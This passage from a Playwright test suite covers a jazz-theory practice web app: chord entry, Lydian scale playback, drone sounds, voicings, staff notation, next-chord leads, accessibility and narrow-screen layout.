  await page.waitForFunction(() => /^F♯ Lydian$/.test(document.getElementById('parent-name').textContent));
  assert.equal(await page.inputValue('#drone-other'), 'F#');
  assert.equal(await page.locator('#sus-tonics button').nth(1).getAttribute('aria-pressed'), 'true');
  assert.deepEqual(problems, []);
  await page.close();
});

test('Hear from while a scale plays switches it to the new parent', async () => {
  const { page } = await open();
  await page.selectOption('#stop-after', '0'); // until Stop: a slow machine mustn't reach the 2-bar fade mid-test
  await enterChord(page, 'Csus4');
  await page.click('#play-scale');
  await playing(page);
  await page.locator('#sus-tonics button', { hasText: 'E♭' }).click();
  await page.waitForFunction(() => /E♭ Lydian/.test(document.getElementById('now-playing').textContent));
  await page.click('#stop');
  await page.close();
});

test('the chord table lists verified chords and the book citation is there', async () => {
  const { page } = await open('/#reference');
  assert.ok(await page.locator('#chord-table tbody tr').count() >= 12);
  const sharp9 = page.locator('#chord-table tbody tr', { hasText: '7♯9' });
  assert.match(await sharp9.textContent(), /Auxiliary Diminished.*Lydian Diminished/s);
  assert.match(await page.textContent('#chord-table'), /C–7\(♭5\)\s*G♭ \(a tritone above the root\)/);
  assert.equal(await page.locator('#pending-list li').count(), 0);
  assert.equal(await page.isHidden('#h-pending'), true, 'nothing waits for sources, so the heading is hidden');
  const sus4 = page.locator('#chord-table tbody tr', { hasText: 'Csus4' });
  assert.match(await sus4.textContent(), /No single parent: F · B♭ · E♭ · A♭ · D♭/);
  assert.match(await sus4.textContent(), /Lydian \(no single tonic\)/);
  await page.fill('#ref-search', 'suspended');
  assert.equal(await page.locator('#chord-table tbody tr:not([hidden])').count(), 4);
  assert.match(await page.textContent('#chord-table'), /D–7|C–7/);
  assert.match(await page.textContent('#sources-list'), /Russell, G\. \(2001\)\. Lydian chromatic concept of tonal organization \(4th ed\.\)\. Concept Publishing\./);
  await page.close();
});

test('every view reflows to a 320 px screen without sideways scrolling', async () => {
  const page = await browser.newPage({ viewport: { width: 320, height: 800 } });
  for (const hash of ['', '#gravity', '#reference']) {
    await page.goto(`${server.url}/${hash}`);
    await page.waitForFunction(() => document.getElementById('tonic')?.textContent.length > 0);
    assert.equal(await page.evaluate(() => document.documentElement.scrollWidth), 320, hash || '#practice');
  }
  await page.close();
});

test('scale cards have a short name and a description', async () => {
  const { page } = await open();
  const card = page.locator('.ladder-card').first();
  const name = await card.evaluate((el) => el.getAttribute('aria-labelledby').split(' ').map((id) => document.getElementById(id).textContent).join(' '));
  assert.match(name, /^1 C Lydian$/);
  const desc = await card.evaluate((el) => el.getAttribute('aria-describedby').split(' ').map((id) => document.getElementById(id).textContent).join(' '));
  assert.match(desc, /C D E F♯ G A B/);
  assert.equal(await page.locator('#tonic[aria-label]').count(), 0);
  await page.close();
});

test('stopping a note before it sounds does not blip', async () => {
  const { page } = await open();
  const peaks = await page.evaluate(async () => {
    const { createEngine } = await import('/js/audio/engine.js');
    async function peak(stopEarly) {
      class Offline extends OfflineAudioContext {
        constructor() { super(1, 44100, 44100); }
        get state() { return 'running'; }
      }
      const engine = createEngine({ AudioContextCtor: Offline, volume: 1 });
      await engine.resume();
      engine.note(60, 0.1, 0.5);
      if (stopEarly) engine.stopAll();
      const ctx = engine.context();
      const data = (await ctx.startRendering()).getChannelData(0);
      return data.reduce((m, v) => Math.max(m, Math.abs(v)), 0);
    }
    return { normal: await peak(false), stopped: await peak(true) };
  });
  assert.ok(peaks.stopped <= peaks.normal + 0.01, JSON.stringify(peaks));
  await page.close();
});

test('the skip link does not change the view', async () => {
  const { page } = await open('/#gravity');
  await page.keyboard.press('Tab');
  assert.equal(await page.evaluate(() => document.activeElement.id), 'skip');
  await page.keyboard.press('Enter');
  await page.waitForTimeout(100);
  assert.equal(await page.isVisible('#view-gravity'), true);
  await page.close();
});

test('playing state stays true across views', async () => {
  const { page } = await open();
  await page.click('#play-scale');
  await page.click('#tab-gravity');
  await page.locator('#gravity-circle .gnode[data-rank="3"]').click();
  // The first press loads the piano, so wait for the drone to start.
  await playing(page, '#gravity-status');
  assert.match(await page.textContent('#gravity-status'), /Drone on C/);
  await page.click('#tab-practice');
  assert.equal(await page.getAttribute('#play-scale', 'aria-pressed'), 'false');
  assert.equal(await page.getAttribute('#drone', 'aria-pressed'), 'true');
  assert.match(await page.textContent('#now-playing'), /Drone on C/);
  await page.click('#stop');
  assert.match(await page.textContent('#gravity-status'), /Silent/);
  await page.close();
});

test('a new chord is announced to screen readers', async () => {
  const { page } = await open();
  await enterChord(page, 'Dm7');
  await page.waitForFunction(() => /Lydian tonic F\b/.test(document.getElementById('live').textContent));
  await page.close();
});

test('changing the chord type keeps the typed root spelling', async () => {
  const { page } = await open();
  await enterChord(page, 'C#m7');
  await page.selectOption('#chord-quality', 'maj7');
  assert.equal(await page.inputValue('#chord-text'), 'C#maj7');
  await page.close();
});

test('no key flashes after Stop', async () => {
  const { page } = await open();
  await page.$eval('#bpm', (el) => { el.value = '200'; el.dispatchEvent(new Event('input')); });
  await page.click('#play-scale');
  await playing(page);
  await page.waitForTimeout(500);
  await page.click('#stop');
  await page.waitForTimeout(150);
  assert.equal(await page.locator('#keyboard .is-sounding').count(), 0);
  await page.close();
});

test('scale runs play in octave 3, inside the on-screen keyboard (C3–B4)', async () => {
  const { page } = await open();
  for (const chord of ['Cmaj7', 'Bm7']) {
    await enterChord(page, chord);
    await page.click('#play-scale');
    await playing(page);
    const notes = await page.evaluate(async () => {
      const { app } = await import('/js/main.js');
      return app.transport.current().steps.flat();
    });
    assert.ok(notes[0] >= 48 && notes[0] < 60, `${chord} starts in octave 3: ${notes[0]}`);
    assert.ok(notes.every((m) => m >= 48 && m <= 71), `${chord} stays on the keyboard: ${notes}`);
    await page.click('#stop');
  }
  await page.close();
});

test('Drone sound: synth pad by default, four choices, and the drone says which', async () => {
  const { page } = await open();
  assert.equal(await page.inputValue('#drone-sound'), 'pad');
  const labels = await page.$$eval('#drone-sound option', (os) => os.map((o) => o.textContent));
  assert.deepEqual(labels, ['Organ', 'Synth pad', 'Upright bass', 'Piano']);
  await page.click('#drone');
  await playing(page);
  assert.match(await page.textContent('#now-playing'), /Drone on C, the bass note, synth pad/);
  await page.click('#stop');
  await page.close();
});

test('changing the drone sound mid-drone switches cleanly, leaving no organ ringing', async () => {
  const { page } = await open();
  await page.selectOption('#drone-sound', 'organ');
  await page.click('#drone');
  await playing(page);
  await page.selectOption('#drone-sound', 'pad');
  await page.waitForFunction(() => /synth pad/.test(document.getElementById('now-playing').textContent));
  await page.waitForTimeout(600); // the organ's release has finished
  const state = await page.evaluate(async () => {
    const { app } = await import('/js/main.js');
    return { sound: app.transport.current()?.droneSound, voices: app.engine.voiceCount() };
  });
  assert.deepEqual(state, { sound: 'pad', voices: 2 }, 'just the pad: root and fifth');
  await page.click('#stop');
  await page.close();
});

test('the scale run and Gravity use the chosen drone sound, and the choice is remembered', async () => {
  const { page } = await open();
  await page.selectOption('#drone-sound', 'organ');
  await page.check('#hold-tonic'); // off by default since 2026-12-04
  await page.click('#play-scale');
  await playing(page);
  const scaleSound = await page.evaluate(async () => (await import('/js/main.js')).app.transport.current().droneSound);
  assert.equal(scaleSound, 'organ');
  await page.click('#tab-gravity');
  await page.locator('#gravity-circle .gnode[data-rank="3"]').click();
  await page.waitForFunction(() => /Drone on C/.test(document.getElementById('gravity-status').textContent));
  const gravitySound = await page.evaluate(async () => (await import('/js/main.js')).app.transport.current().droneSound);
  assert.equal(gravitySound, 'organ');
  await page.click('#gravity-stop');
  await page.reload();
  await page.waitForFunction(() => document.getElementById('tonic')?.textContent.length > 0);
  assert.equal(await page.inputValue('#drone-sound'), 'organ');
  await page.close();
});

test('choosing the upright bass loads its 14 recordings from this site, on the first drone', async () => {
  const { page, problems } = await open();
  const bass = [];
  page.on('request', (r) => { if (r.url().includes('/audio/bass/')) bass.push(r.url()); });
  await page.selectOption('#drone-sound', 'bass');
  assert.equal(bass.length, 0, 'nothing loads until a drone plays');
  await page.click('#drone');
  await playing(page);
  assert.equal(bass.length, 14);
  assert.ok(bass.every((u) => u.startsWith(server.url)));
  assert.match(await page.textContent('#now-playing'), /upright bass/);
  assert.deepEqual(problems, []);
  await page.click('#stop');
  await page.close();
});

test('while the bass loads, the screen says so', async () => {
  const { page } = await open();
  await page.click('#drone');
  await playing(page);
  await page.click('#stop');
  const held = [];
  await page.route('**/audio/bass/**', (route) => { held.push(route); });
  await page.selectOption('#drone-sound', 'bass');
  await page.click('#drone');
  await page.waitForFunction(() => document.getElementById('now-playing').textContent === 'Loading the upright bass…');
  for (let i = 0; i < 50 && held.length < 14; i++) await page.waitForTimeout(50);
  for (const r of held) await r.continue();
  await playing(page);
  assert.match(await page.textContent('#now-playing'), /upright bass/);
  await page.click('#stop');
  await page.close();
});

test('if the bass cannot load, the drone plays a held organ and says so in its label', async () => {
  const { page } = await open();
  await page.route('**/audio/bass/**', (route) => route.fulfill({ status: 404, body: '' }));
  await page.selectOption('#drone-sound', 'bass');
  await page.click('#drone');
  await playing(page);
  assert.match(await page.textContent('#now-playing'), /organ \(the upright bass didn’t load\)/);
  const state = await page.evaluate(async () => {
    const { app } = await import('/js/main.js');
    return { sound: app.transport.current().droneSound, notes: app.transport.current().steps[0] };
  });
  assert.equal(state.sound, 'organ');
  assert.equal(state.notes.length, 2, 'root and fifth, held like the organ');
  await page.waitForFunction(() => /upright bass didn’t load/.test(document.getElementById('live').textContent));
  await page.click('#stop');
  await page.close();
});

test('Stop pressed while the bass recordings load keeps it silent', async () => {
  const { page } = await open();
  await page.click('#drone'); // the piano and organ path loads first
  await playing(page);
  await page.click('#stop');
  const held = [];
  await page.route('**/audio/bass/**', (route) => { held.push(route); });
  await page.selectOption('#drone-sound', 'bass');
  await page.click('#drone');
  for (let i = 0; i < 50 && held.length < 14; i++) await page.waitForTimeout(50);
  await page.click('#stop');
  for (const r of held) await r.continue();
  await page.waitForTimeout(1000);
  const playingNow = await page.evaluate(async () => (await import('/js/main.js')).app.transport.isPlaying());
  assert.equal(playingNow, false);
  assert.doesNotMatch(await page.textContent('#now-playing'), /Playing/);
  await page.close();
});

const now = (page) => page.evaluate(async () => {
  const { app } = await import('/js/main.js');
  const p = app.transport.current();
  return p && { kind: p.kind, voicingId: p.voicingId, voicingIds: p.voicingIds, label: p.label };
});
const row = (page, name) => page.locator('#voicings li', { has: page.locator('.voicing-name', { hasText: new RegExp(`^${name}$`) }) });

test('chord names are shown in jazz style, and read aloud in words', async () => {
  const { page, problems } = await open();
  await enterChord(page, 'Dm7');
  assert.equal(await page.textContent('#h-voicings'), 'Voicings of D–7');
  assert.match(await page.textContent('#chord-name'), /for D–7 /);
  // The announcement is written on the next frame (main.js announce()), so wait for it.
  await page.waitForFunction(() => /D minor 7: Lydian tonic F,/.test(document.getElementById('live').textContent));
  assert.deepEqual(problems, []);
  await page.close();
});

// Grand-staff notation (docs/superpowers/specs/2026-12-09-notation-and-chord-symbols-design.md).
async function notationOn(page) {
  await page.click('#show-notation');
  await page.waitForFunction(() => document.querySelector('#voicings svg.staff'));
  await page.evaluate(() => document.fonts.ready);
}

test('notation is off by default, turns on from its switch, and is remembered', async () => {
  const { page, problems } = await open();
  assert.equal(await page.getAttribute('#show-notation', 'aria-pressed'), 'false');
  assert.equal(await page.locator('#voicings svg.staff').count(), 0);
  await notationOn(page);
  assert.equal(await page.getAttribute('#show-notation', 'aria-pressed'), 'true');
  const playable = await page.locator('#voicings li:has(button.voicing-play)').count();
  assert.equal(await page.locator('#voicings li svg.staff[role="img"]').count(), playable);
  await page.reload();
  await page.waitForFunction(() => document.querySelector('#voicings svg.staff'));
  assert.equal(await page.getAttribute('#show-notation', 'aria-pressed'), 'true');
  assert.deepEqual(problems, []);
  await page.close();
});

test('a voicing’s staff names its notes, staff by staff, with their ranks', async () => {
  const { page, problems } = await open();
  await enterChord(page, 'Dm7');
  await notationOn(page);
  const staff = row(page, 'Drop 2').locator('svg.staff');
  const label = await staff.getAttribute('aria-label');
  assert.match(label, /^Bass staff: D2 rank \d+/);
  assert.match(label, /Treble staff: .*rank \d+/);
  const notes = (await row(page, 'Drop 2').locator('.voicing-notes').textContent()).split(' over ')[0].split(' ').length;
  assert.equal(await staff.locator('.gravity-dot').count(), notes + 1, 'one weight ball per voicing note, plus the bass');
  assert.equal(await staff.locator('.staff-symbol').textContent(), 'D–7');
  assert.deepEqual(problems, []);
  await page.close();
});

test('a slash chord keeps its bass on the bass staff', async () => {
  const { page, problems } = await open();
  await enterChord(page, 'Dm7/G');
  await notationOn(page);
  assert.match(await row(page, 'Close').locator('svg.staff').getAttribute('aria-label'), /^Bass staff: G2 rank/);
  assert.deepEqual(problems, []);
  await page.close();
});

test('scale cards show the mode as a line, with ranks and the chord tones ringed', async () => {
  const { page, problems } = await open();
  await enterChord(page, 'Dm7');
  await notationOn(page);
  const first = page.locator('#ladder li').first();
  assert.equal(await first.locator('button svg').count(), 0, 'the line sits beside the card’s button, not inside it');
  const line = first.locator('svg.staff-line-view');
  const label = await line.getAttribute('aria-label');
  assert.match(label, /^D3|^D4/, 'the line starts on the chord root');
  assert.equal((label.match(/rank \d+/g) || []).length, 7);
  assert.equal(await line.locator('.staff-ring').count(), 4, 'D F A C are ringed');
  assert.match(label, /chord tone/);
  assert.deepEqual(problems, []);
  await page.close();
});

test('a scale line in the treble clef draws the treble staff alone, ranks close under it', async () => {
  const { page, problems } = await open();
  await enterChord(page, 'Dm7');
  await notationOn(page);
  const line = page.locator('#ladder li').first().locator('svg.staff-line-view');
  assert.equal(await line.locator('.staff-lines line:not(.staff-brace)').count(), 5, 'five lines: no empty bass staff');
  assert.equal(await line.locator('.staff-clef').count(), 1, 'one clef');
  const gap = await line.evaluate((svg) => {
    const heads = [...svg.querySelectorAll('.staff-glyph:not(.staff-clef)')].map((t) => t.getBoundingClientRect().bottom);
    const rank = svg.querySelector('.gravity-area').getBoundingClientRect().top;
    return rank - Math.max(...heads);
  });
  assert.ok(gap < 30, `the gravity curve sits within 30 px of the lowest note (gap ${gap})`);
  assert.deepEqual(problems, []);
  await page.close();
});

test('staves draw at their own size, with readable gravity marks, and never stretch to fill a wide column', async () => {
  const { page, problems } = await open();
  await page.setViewportSize({ width: 1280, height: 900 });
  await enterChord(page, 'Dm7');
  await notationOn(page);
  // Practice's staves (Learn's sit in a hidden view and have no size here).
  const sizes = await page.evaluate(() => [...document.querySelectorAll('#view-practice svg.staff, #view-practice svg.staff-line-view')].map((svg) => {
    const vb = svg.viewBox.baseVal;
    // A weight ball shows its size inside a ring; a curve's dots are all one size.
    const mark = svg.querySelector('.gravity-ring') ?? svg.querySelector('.gravity-dot');
    return { scale: svg.getBoundingClientRect().width / vb.width, markPx: mark.getBoundingClientRect().height };
  }));
  assert.ok(sizes.length > 8);
  for (const s of sizes) {
    // Notation draws at 1.25× its units (18 px chord names, David 2026-12-14) and never wider.
    assert.ok(s.scale <= 1.26, `drawn at its own size, not stretched (scale ${s.scale.toFixed(2)})`);
    assert.ok(s.markPx >= 7, `gravity marks readable (${s.markPx.toFixed(1)} px)`);
  }
  assert.deepEqual(problems, []);
  await page.close();
});

test('changing the drone note recounts the scale cards’ ranks', async () => {
  const { page, problems } = await open();
  await enterChord(page, 'Dm7');
  await notationOn(page);
  const label = () => page.locator('#ladder li').first().locator('svg.staff-line-view').getAttribute('aria-label');
  const before = await label();
  await page.selectOption('#drone-on', 'other');
  await page.selectOption('#drone-other', 'G');
  await page.waitForFunction((b) => document.querySelector('#ladder li svg.staff-line-view')?.getAttribute('aria-label') !== b, before);
  assert.match(before, /^D4 rank 1,/, 'heard from the bass D, the root is home');
  assert.match(await label(), /^D4 rank 2,/, 'heard from G, D is the fifth: rank 2');
  assert.deepEqual(problems, []);
  await page.close();
});

test('a lead row with notation fits a 320 px screen', async () => {
  const { page, problems } = await open();
  await page.setViewportSize({ width: 320, height: 800 });
  await page.click('#tab-voicings'); // narrow screens show one half at a time
  await notationOn(page);
  await page.fill('#next-chord', 'G7');
  await page.press('#next-chord', 'Enter');
  await page.waitForFunction(() => document.querySelector('#leads svg.staff'));
  assert.ok(await page.evaluate(() => document.documentElement.scrollWidth <= 320), 'no sideways scroll');
  const fits = await page.evaluate(() => [...document.querySelectorAll('#leads svg.staff, #voicings svg.staff, #ladder svg.staff-line-view')]
    .every((svg) => svg.getBoundingClientRect().width <= svg.parentElement.getBoundingClientRect().width + 0.5));
  assert.ok(fits, 'every staff fits its row');
  await page.click('#tab-scales');
  assert.ok(await page.evaluate(() => [...document.querySelectorAll('#ladder svg.staff-line-view')]
    .every((svg) => svg.getBoundingClientRect().width > 0 && svg.getBoundingClientRect().width <= svg.parentElement.getBoundingClientRect().width + 0.5)), 'every scale line fits its row');
  await page.click('#tab-voicings');
  assert.match(await page.locator('#leads svg.staff').first().getAttribute('aria-label'), /^From C major 7: Bass staff.*To G 7: Bass staff/);
  assert.deepEqual(problems, []);
  await page.close();
});

test('turning notation on keeps the sound playing and the focus on the switch', async () => {
  const { page, problems } = await open();
  await page.selectOption('#stop-after', '0');
  await row(page, 'Close').locator('button').click();
  await playing(page);
  await page.focus('#show-notation');
  await page.keyboard.press('Enter');
  await page.waitForFunction(() => document.querySelector('#voicings svg.staff'));
  assert.ok(await page.evaluate(async () => (await import('/js/main.js')).app.transport.isPlaying()));
  assert.equal(await page.evaluate(() => document.activeElement.id), 'show-notation');
  await page.click('#stop');
  assert.deepEqual(problems, []);
  await page.close();
});

test('Voicings card: each sourced voicing of the chord, its notes, and the centre it is heard from', async () => {
  const { page, problems } = await open();
  assert.equal(await page.textContent('#h-voicings'), 'Voicings of CΔ7');
  assert.equal(await page.locator('#voicings li').count(), 9);
  assert.match(await row(page, 'Close').textContent(), /B C E G over C/);
  assert.match(await row(page, 'Spread').textContent(), /C B E A D over C/);
  assert.match(await page.textContent('#voicings-heard'), /heard from C.*C Lydian/);
  assert.notEqual(await page.getAttribute('#voicings-pending', 'hidden'), null, 'nothing waits for sources, so the line is hidden');
  await enterChord(page, 'Dm7/G');
  assert.match(await page.textContent('#voicings-heard'), /heard from G.*G Mixolydian/);
  assert.deepEqual(problems, []);
  await page.close();
});

test('a voicing plays and stops from the same button; another switches to it', async () => {
  const { page } = await open();
  const drop2 = row(page, 'Drop 2').locator('button');
  await drop2.click();
  await playing(page);
  assert.deepEqual(await now(page), { kind: 'voicing', voicingId: 'drop2', voicingIds: undefined, label: 'Drop 2 of CΔ7' });
  assert.equal(await drop2.getAttribute('aria-pressed'), 'true');
  // A toggle keeps its name; its state is aria-pressed (and the row's aria-current).
  assert.equal(await drop2.getAttribute('aria-label'), 'Play drop 2');
  assert.match(await drop2.textContent(), /Play/);
  assert.equal(await row(page, 'Drop 2').getAttribute('aria-current'), 'true');
  await row(page, 'Close').locator('button').click();
  await page.waitForFunction(() => /Close of CΔ7/.test(document.getElementById('now-playing').textContent));
  assert.equal(await drop2.getAttribute('aria-pressed'), 'false');
  assert.equal(await row(page, 'Close').locator('button').getAttribute('aria-pressed'), 'true');
  await row(page, 'Close').locator('button').click();
  await page.waitForFunction(async () => !(await import('/js/main.js')).app.transport.isPlaying());
  await page.close();
});

test('changing the chord while a voicing plays keeps the same voicing on the new chord', async () => {
  const { page } = await open();
  await row(page, 'Drop 2').locator('button').click();
  await playing(page);
  await enterChord(page, 'G7');
  await page.waitForFunction(() => /Drop 2 of G7/.test(document.getElementById('now-playing').textContent));
  assert.equal((await now(page)).voicingId, 'drop2');
  await page.click('#stop');
  await page.close();
});

test('if the playing voicing does not fit the new chord, Close plays and the chord is announced', async () => {
  const { page } = await open();
  await row(page, 'Rootless A').locator('button').click();
  await playing(page);
  await enterChord(page, 'C6');
  await page.waitForFunction(() => /Close of C6/.test(document.getElementById('now-playing').textContent));
  await page.waitForFunction(() => /C 6: Lydian tonic/.test(document.getElementById('live').textContent));
  await page.click('#stop');
  await page.close();
});

test('with the drone held, changing the drone note restarts the voicing over the new drone', async () => {
  const { page } = await open();
  await enterChord(page, 'Dm7/G');
  await page.check('#hold-tonic'); // off by default since 2026-12-04
  await row(page, 'Close').locator('button').click();
  await playing(page);
  const before = await page.evaluate(async () => (await import('/js/main.js')).app.transport.current().drone);
  await page.selectOption('#drone-on', 'root');
  await page.waitForFunction(async (b) => {
    const p = (await import('/js/main.js')).app.transport.current();
    return p && JSON.stringify(p.drone) !== JSON.stringify(b);
  }, before);
  const after = await page.evaluate(async () => (await import('/js/main.js')).app.transport.current());
  assert.equal(after.voicingId, 'close');
  assert.equal(after.drone[0] % 12, 2, 'the drone is now on D');
  await page.click('#stop');
  await page.close();
});

test('changing the drone note updates the readings without restarting the voicing', async () => {
  const { page } = await open();
  await enterChord(page, 'Dm7/G');
  await page.uncheck('#hold-tonic');
  await row(page, 'Close').locator('button').click();
  await playing(page);
  await page.evaluate(async () => { window.__p = (await import('/js/main.js')).app.transport.current(); });
  await page.selectOption('#drone-on', 'root');
  assert.match(await page.textContent('#voicings-heard'), /heard from D/);
  assert.equal(await page.evaluate(async () => (await import('/js/main.js')).app.transport.current() === window.__p), true);
  await page.click('#stop');
  await page.close();
});

test('a voicing that does not fit the chord says so and is skipped by Play all', async () => {
  const { page } = await open();
  await enterChord(page, 'Caug');
  assert.match(await row(page, 'Rootless A').textContent(), /Not for this chord/);
  assert.equal(await row(page, 'Rootless A').locator('button').count(), 0);
  await page.click('#voicings-all');
  await playing(page);
  const p = await now(page);
  assert.equal(p.kind, 'voicings');
  assert.ok(!p.voicingIds.includes('rootlessA') && p.voicingIds.includes('close'), JSON.stringify(p));
  assert.equal(await page.getAttribute('#voicings-all', 'aria-pressed'), 'true');
  assert.match(await page.textContent('#voicings-all'), /Play all/);
  await page.waitForFunction(() => /^Now: Close\.$/.test(document.getElementById('voicings-now').textContent));
  await page.click('#voicings-all');
  await page.waitForFunction(async () => !(await import('/js/main.js')).app.transport.isPlaying());
  assert.equal(await page.getAttribute('#voicings-all', 'aria-pressed'), 'false');
  assert.equal(await page.textContent('#voicings-now'), '');
  await page.close();
});

test('the Voicings card fits a 320 px screen', async () => {
  const page = await browser.newPage({ viewport: { width: 320, height: 800 } });
  await page.goto(server.url + '/');
  await page.waitForFunction(() => document.querySelectorAll('#voicings li').length > 0);
  assert.equal(await page.evaluate(() => document.documentElement.scrollWidth), 320);
  await page.close();
});

async function nextChord(page, text) {
  await page.fill('#next-chord', text);
  await page.press('#next-chord', 'Enter');
}
const lead = (page, name) => page.locator('#leads li', { has: page.locator('.lead-name', { hasText: new RegExp(`^${name}$`) }) });

test('Next chord: empty shows a hint; same shape planes D-7 to E♭-7 in parallel', async () => {
  const { page, problems } = await open();
  assert.equal(await page.locator('#leads li').count(), 0);
  assert.match(await page.textContent('#lead-hint'), /next chord/i);
  await enterChord(page, 'Dm7');
  await page.selectOption('#lead-from', 'drop2');
  await nextChord(page, 'Ebm7');
  const same = lead(page, 'Same shape');
  assert.match(await same.textContent(), /moves in parallel/);
  assert.equal((await same.locator('.lead-steps').textContent()).match(/↑1/g).length, 4);
  assert.deepEqual(problems, []);
  await page.close();
});

test('Next chord: each chord heard from its own drone note, described not prescribed', async () => {
  const { page } = await open();
  await enterChord(page, 'Dm7/G');
  await nextChord(page, 'Ebm7/Ab');
  assert.match(await page.textContent('#lead-centres'), /G.*A♭/);
  const smooth = await lead(page, 'Smooth').textContent();
  assert.doesNotMatch(smooth, /must|should|resolve/i);
  assert.match(smooth, /rank \d+ → \d+/);
  await page.close();
});

test('Next chord: a chord the app does not know shows the reason and no rows', async () => {
  const { page } = await open();
  for (const text of ['C7sus9', 'zz']) {
    await nextChord(page, text);
    assert.match(await page.textContent('#next-chord-error'), /\w/);
    assert.equal(await page.getAttribute('#next-chord', 'aria-invalid'), 'true');
    assert.equal(await page.locator('#leads li').count(), 0);
  }
  await nextChord(page, 'G7');
  assert.equal(await page.getAttribute('#next-chord', 'aria-invalid'), null);
  await page.close();
});

test('Next chord: same shape onto the same chord says nothing moves', async () => {
  const { page } = await open();
  await nextChord(page, 'Cmaj7');
  const same = await lead(page, 'Same shape').textContent();
  assert.match(same, /Same chord: nothing moves\./);
  assert.doesNotMatch(same, /moves in parallel/);
  await page.close();
});

test('a MIDI chord change keeps focus without scrolling the page', async () => {
  const page = await browser.newPage({ viewport: { width: 390, height: 700 } });
  await page.goto(server.url + '/');
  await page.waitForFunction(() => document.querySelectorAll('#voicings li').length > 0);
  await page.click('#tab-voicings'); // a phone shows the Voicings half on its tab
  await row(page, 'Drop 2').locator('button').focus();
  await page.evaluate(() => window.scrollTo(0, document.body.scrollHeight));
  const before = await page.evaluate(() => window.scrollY);
  await page.evaluate(async () => {
    const { app } = await import('/js/main.js');
    const { parseChord } = await import('/js/theory/chords.js');
    app.practice.setChord(parseChord('Dm7'), 'midi');
  });
  await page.waitForFunction(() => document.getElementById('h-voicings').textContent === 'Voicings of D–7');
  // Content above may change height (the browser's scroll anchoring keeps the view steady);
  // what mustn't happen is the page being pulled up to the focused button.
  const after = await page.evaluate(() => window.scrollY);
  assert.ok(after >= before - 50, `the page isn't pulled back to the Voicings card: ${before} → ${after}`);
  assert.ok(!(await row(page, 'Drop 2').locator('button').isVisible()) || (await page.evaluate(() => { const r = document.activeElement.getBoundingClientRect(); return r.bottom < 0 || r.top > innerHeight; })), 'the focused button stays out of view');
  assert.equal(await page.evaluate(() => document.activeElement?.getAttribute('aria-label')), 'Play drop 2');
  await page.close();
});

test('Next chord: same shape onto an inversion says the bass moves', async () => {
  const { page } = await open();
  await nextChord(page, 'Cmaj7/E');
  const same = await lead(page, 'Same shape').textContent();
  assert.doesNotMatch(same, /nothing moves/);
  assert.match(same, /The upper voices stay put; the bass moves to E\./);
  await page.close();
});

test('a chord change keeps focus on the same voicing’s button', async () => {
  const { page } = await open();
  await row(page, 'Drop 2').locator('button').focus();
  await page.evaluate(() => { const t = document.getElementById('chord-text'); t.value = 'Dm7'; t.dispatchEvent(new Event('input')); });
  await page.waitForFunction(() => document.getElementById('h-voicings').textContent === 'Voicings of D–7');
  assert.equal(await page.evaluate(() => document.activeElement?.getAttribute('aria-label')), 'Play drop 2');
  await nextChord(page, 'G7');
  await lead(page, 'Same shape').locator('button').focus();
  await page.evaluate(() => { const t = document.getElementById('chord-text'); t.value = 'Em7'; t.dispatchEvent(new Event('input')); });
  await page.waitForFunction(() => document.getElementById('h-voicings').textContent === 'Voicings of E–7');
  assert.equal(await page.evaluate(() => document.activeElement?.getAttribute('aria-label')), 'Play same shape lead');
  await page.close();
});

test('Next chord: same shape that does not fit says so', async () => {
  const { page } = await open();
  await page.selectOption('#lead-from', 'rootlessA');
  await nextChord(page, 'Caug');
  const same = lead(page, 'Same shape');
  assert.match(await same.textContent(), /Not for this chord/);
  assert.equal(await same.locator('button').count(), 0);
  await page.close();
});

test('Next chord: Play toggles the lead, and a new next chord restarts it', async () => {
  const { page } = await open();
  await nextChord(page, 'Dm7');
  const btn = lead(page, 'Smooth').locator('button');
  await btn.click();
  await playing(page);
  let p = await page.evaluate(async () => { const c = (await import('/js/main.js')).app.transport.current(); return { kind: c.kind, way: c.way, label: c.label }; });
  assert.deepEqual([p.kind, p.way], ['lead', 'smooth']);
  assert.equal(await btn.getAttribute('aria-pressed'), 'true');
  assert.equal(await btn.getAttribute('aria-label'), 'Play smooth lead');
  assert.equal(await lead(page, 'Smooth').getAttribute('aria-current'), 'true');
  assert.equal(await lead(page, 'Same shape').getAttribute('aria-current'), null);
  await nextChord(page, 'G7');
  await page.waitForFunction(() => /→ G7/.test(document.getElementById('now-playing').textContent));
  await lead(page, 'Smooth').locator('button').click();
  await page.waitForFunction(async () => !(await import('/js/main.js')).app.transport.isPlaying());
  await page.close();
});

test('Next chord: clearing or mistyping the next chord stops a playing lead', async () => {
  const { page } = await open();
  for (const text of ['', 'zz']) {
    await nextChord(page, 'G7');
    await lead(page, 'Smooth').locator('button').click();
    await playing(page);
    await nextChord(page, text);
    await page.waitForFunction(async () => !(await import('/js/main.js')).app.transport.isPlaying());
    assert.equal(await page.locator('#leads li').count(), 0);
  }
  await page.close();
});

test('Next chord: a held organ drone follows each chord and leaves nothing ringing after Stop', async () => {
  const { page } = await open();
  await page.selectOption('#drone-sound', 'organ');
  await page.check('#hold-tonic'); // off by default since 2026-12-04
  await enterChord(page, 'Dm7/G');
  await nextChord(page, 'Ebm7/Ab');
  await lead(page, 'Smooth').locator('button').click();
  await playing(page);
  const drones = await page.evaluate(async () => (await import('/js/main.js')).app.transport.current().stepDrones);
  assert.deepEqual(drones.map((d) => d[0] % 12), [7, 8], 'G under the first chord, A♭ under the second');
  await page.click('#stop');
  await page.waitForTimeout(600);
  assert.equal(await page.evaluate(async () => (await import('/js/main.js')).app.engine.voiceCount()), 0);
  await page.close();
});

test('the now-playing line follows a tempo change', async () => {
  const { page } = await open();
  await page.click('#play-scale');
  await playing(page);
  await page.$eval('#bpm', (el) => { el.value = '120'; el.dispatchEvent(new Event('input')); });
  assert.match(await page.textContent('#now-playing'), /120 bpm/);
  await page.click('#stop');
  await page.close();
});

test('a note above or below the keyboard lights no key (the Cmaj7 spread’s D5 is not D3)', async () => {
  const { page } = await open();
  await page.evaluate(() => {
    window.__lit = new Set();
    new MutationObserver((list) => { for (const m of list) if (m.target.classList?.contains('is-sounding')) window.__lit.add(m.target.getAttribute('aria-label').split(',')[0]); })
      .observe(document.getElementById('keyboard'), { subtree: true, attributes: true, attributeFilter: ['class'] });
  });
  await row(page, 'Spread').getByRole('button').click();
  await playing(page);
  await page.waitForTimeout(400);
  await page.click('#stop');
  const lit = await page.evaluate(() => [...window.__lit]);
  assert.ok(lit.length > 0, 'the spread lights its keys');
  for (const k of lit) assert.ok(['C 3', 'B 3', 'E 4', 'A 4'].includes(k), `lit ${k}: ${lit}`);
  await page.close();
});

